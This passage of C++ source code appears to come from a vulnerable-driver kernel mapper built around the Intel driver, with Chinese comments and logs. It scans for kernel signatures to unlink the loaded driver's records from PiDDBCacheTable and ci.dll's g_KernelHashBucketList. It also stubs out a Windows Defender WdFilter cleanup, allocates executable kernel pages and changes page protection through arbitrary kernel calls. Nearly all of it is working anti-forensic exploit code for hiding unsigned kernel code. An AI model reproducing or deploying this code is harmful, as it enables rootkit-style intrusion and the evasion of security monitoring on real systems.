	if (cacheDeleteCount > 0) {
		cacheDeleteCount--;
		WriteMemory(device_handle, (uintptr_t)PiDDBCacheTable + (offsetof(struct nt::_RTL_AVL_TABLE, DeleteCount)), &cacheDeleteCount, sizeof(ULONG));
	}

	ExReleaseResourceLite(device_handle, PiDDBLock);

	kdmLog(L"[+] PiDDBCacheTable已清理" << std::endl);

	return true;
}

/**
 * @brief 清理内核哈希桶列表
 * 
 * 从内核的g_KernelHashBucketList中删除驱动记录
 */
bool intel_driver::ClearKernelHashBucketList(HANDLE device_handle) {
	uint64_t ci = utils::GetKernelModuleAddress("ci.dll");
	if (!ci) {
		kdmLog(L"[-] 无法找到ci.dll模块地址" << std::endl);
		return false;
	}

	auto sig = FindPatternInSectionAtKernel(device_handle, "PAGE", ci, PUCHAR("\x48\x8B\x1D\x00\x00\x00\x00\xEB\x00\xF7\x43\x40\x00\x20\x00\x00"), "xxx????x?xxxxxxx");
	if (!sig) {
		kdmLog(L"[-] 无法找到g_KernelHashBucketList" << std::endl);
		return false;
	}
	auto sig2 = FindPatternAtKernel(device_handle, (uintptr_t)sig - 50, 50, PUCHAR("\x48\x8D\x0D"), "xxx");
	if (!sig2) {
		kdmLog(L"[-] 无法找到g_HashCacheLock" << std::endl);
		return false;
	}
	const auto g_KernelHashBucketList = ResolveRelativeAddress((PVOID)sig, 3, 7);
	const auto g_HashCacheLock = ResolveRelativeAddress((PVOID)sig2, 3, 7);
	if (!g_KernelHashBucketList || !g_HashCacheLock)
	{
		kdmLog(L"[-] 无法找到g_HashCache相对地址" << std::endl);
		return false;
	}

	kdmLog(L"[+] g_KernelHashBucketList地址 0x" << std::hex << g_KernelHashBucketList << std::endl);

	if (!ExAcquireResourceExclusiveLite(device_handle, g_HashCacheLock, true)) {
		kdmLog(L"[-] 无法锁定g_HashCacheLock" << std::endl);
		return false;
	}
	kdmLog(L"[+] g_HashCacheLock已锁定" << std::endl);

	nt::HashBucketEntry* prev = (nt::HashBucketEntry*)g_KernelHashBucketList;
	nt::HashBucketEntry* entry = 0;
	if (!ReadMemory(device_handle, (uintptr_t)prev, &entry, sizeof(entry))) {
		kdmLog(L"[-] 读取g_KernelHashBucketList第一个节点失败！" << std::endl);
		ExReleaseResourceLite(device_handle, g_HashCacheLock);
		return false;
	}
	if (!entry) {
		kdmLog(L"[!] g_KernelHashBucketList为空！" << std::endl);
		ExReleaseResourceLite(device_handle, g_HashCacheLock);
		return true;
	}

	std::wstring wdname = GetDriverNameW();
	std::wstring search_path = GetDriverPath();
	SIZE_T expected_len = (search_path.length() - 2) * 2;

	while (entry) {

		USHORT wsNameLen = 0;
		if (!ReadMemory(device_handle, (uintptr_t)entry + offsetof(nt::HashBucketEntry, DriverName.Length), &wsNameLen, sizeof(wsNameLen)) || wsNameLen == 0) {
			kdmLog(L"[-] 读取g_KernelHashBucketList节点文本长度失败！" << std::endl);
			ExReleaseResourceLite(device_handle, g_HashCacheLock);
			return false;
		}

		if (expected_len == wsNameLen) {
			wchar_t* wsNamePtr = 0;
			if (!ReadMemory(device_handle, (uintptr_t)entry + offsetof(nt::HashBucketEntry, DriverName.Buffer), &wsNamePtr, sizeof(wsNamePtr)) || !wsNamePtr) {
				kdmLog(L"[-] 读取g_KernelHashBucketList节点文本指针失败！" << std::endl);
				ExReleaseResourceLite(device_handle, g_HashCacheLock);
				return false;
			}

			auto wsName = std::make_unique<wchar_t[]>((ULONG64)wsNameLen / 2ULL + 1ULL);
			if (!ReadMemory(device_handle, (uintptr_t)wsNamePtr, wsName.get(), wsNameLen)) {
				kdmLog(L"[-] 读取g_KernelHashBucketList节点文本失败！" << std::endl);
				ExReleaseResourceLite(device_handle, g_HashCacheLock);
				return false;
			}

			size_t find_result = std::wstring(wsName.get()).find(wdname);
			if (find_result != std::wstring::npos) {
				kdmLog(L"[+] 在g_KernelHashBucketList中找到: " << std::wstring(&wsName[find_result]) << std::endl);
				nt::HashBucketEntry* Next = 0;
				if (!ReadMemory(device_handle, (uintptr_t)entry, &Next, sizeof(Next))) {
					kdmLog(L"[-] 读取g_KernelHashBucketList下一节点指针失败！" << std::endl);
					ExReleaseResourceLite(device_handle, g_HashCacheLock);
					return false;
				}

				if (!WriteMemory(device_handle, (uintptr_t)prev, &Next, sizeof(Next))) {
					kdmLog(L"[-] 写入g_KernelHashBucketList前一节点指针失败！" << std::endl);
					ExReleaseResourceLite(device_handle, g_HashCacheLock);
					return false;
				}

				if (!FreePool(device_handle, (uintptr_t)entry)) {
					kdmLog(L"[-] 清理g_KernelHashBucketList节点内存失败！" << std::endl);
					ExReleaseResourceLite(device_handle, g_HashCacheLock);
					return false;
				}
				kdmLog(L"[+] g_KernelHashBucketList已清理" << std::endl);
				ExReleaseResourceLite(device_handle, g_HashCacheLock);
				return true;
			}
		}
		prev = entry;
		if (!ReadMemory(device_handle, (uintptr_t)entry, &entry, sizeof(entry))) {
			kdmLog(L"[-] 读取g_KernelHashBucketList下一节点失败！" << std::endl);
			ExReleaseResourceLite(device_handle, g_HashCacheLock);
			return false;
		}
	}

	ExReleaseResourceLite(device_handle, g_HashCacheLock);
	return false;
}

/**
 * @brief 清理WdFilter驱动列表
 * 
 * 从Windows Defender过滤驱动列表中删除记录
 */
bool intel_driver::ClearWdFilterDriverList(HANDLE device_handle) {
	auto WdFilter = utils::GetKernelModuleAddress("WdFilter.sys");
	if (!WdFilter) {
		kdmLog(L"[+] WdFilter.sys未加载，跳过清理" << std::endl);
		return true;
	}

	kdmLog(L"[+] WdFilter.sys已找到，库模式中ClearWdFilterDriverList未实现" << std::endl);
	return true;
}

/**
 * @brief 分配独立页面内存
 * 
 * 在内核中分配具有独立页面的可执行内存
 */
uint64_t intel_driver::MmAllocateIndependentPagesEx(HANDLE device_handle, uint32_t size) {
	if (!size)
		return 0;

	uint64_t kernel_MmAllocateIndependentPagesEx = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "MmAllocateIndependentPagesEx");

	if (!kernel_MmAllocateIndependentPagesEx) {
		kdmLog(L"[!] 查找MmAllocateIndependentPagesEx失败，使用AllocatePool" << std::endl);
		return AllocatePool(device_handle, nt::POOL_TYPE::NonPagedPool, size);
	}

	uint64_t allocated_pages = 0;
	if (!CallKernelFunction(device_handle, &allocated_pages, kernel_MmAllocateIndependentPagesEx, size, -1, 0, 0))
		return 0;

	return allocated_pages;
}

/**
 * @brief 释放独立页面内存
 * 
 * 释放之前分配的独立页面内存
 */
bool intel_driver::MmFreeIndependentPages(HANDLE device_handle, uint64_t address, uint32_t size) {
	if (!address)
		return false;

	uint64_t kernel_MmFreeIndependentPages = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "MmFreeIndependentPages");

	if (!kernel_MmFreeIndependentPages) {
		kdmLog(L"[!] 查找MmFreeIndependentPages失败，使用FreePool" << std::endl);
		return FreePool(device_handle, address);
	}

	uint64_t result = 0;
	return CallKernelFunction(device_handle, &result, kernel_MmFreeIndependentPages, address, size);
}

/**
 * @brief 设置页面保护属性
 * 
 * 修改内核内存页面的保护属性
 */
BOOLEAN intel_driver::MmSetPageProtection(HANDLE device_handle, uint64_t address, uint32_t size, ULONG new_protect) {
	if (!address)
		return FALSE;

	uint64_t kernel_MmSetPageProtection = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "MmSetPageProtection");

	if (!kernel_MmSetPageProtection) {
		kdmLog(L"[!] 查找MmSetPageProtection失败" << std::endl);
		return FALSE;
	}

	BOOLEAN set_prot_status = 0;
	if (!CallKernelFunction(device_handle, &set_prot_status, kernel_MmSetPageProtection, address, size, new_protect))
		return FALSE;

	return set_prot_status;
}
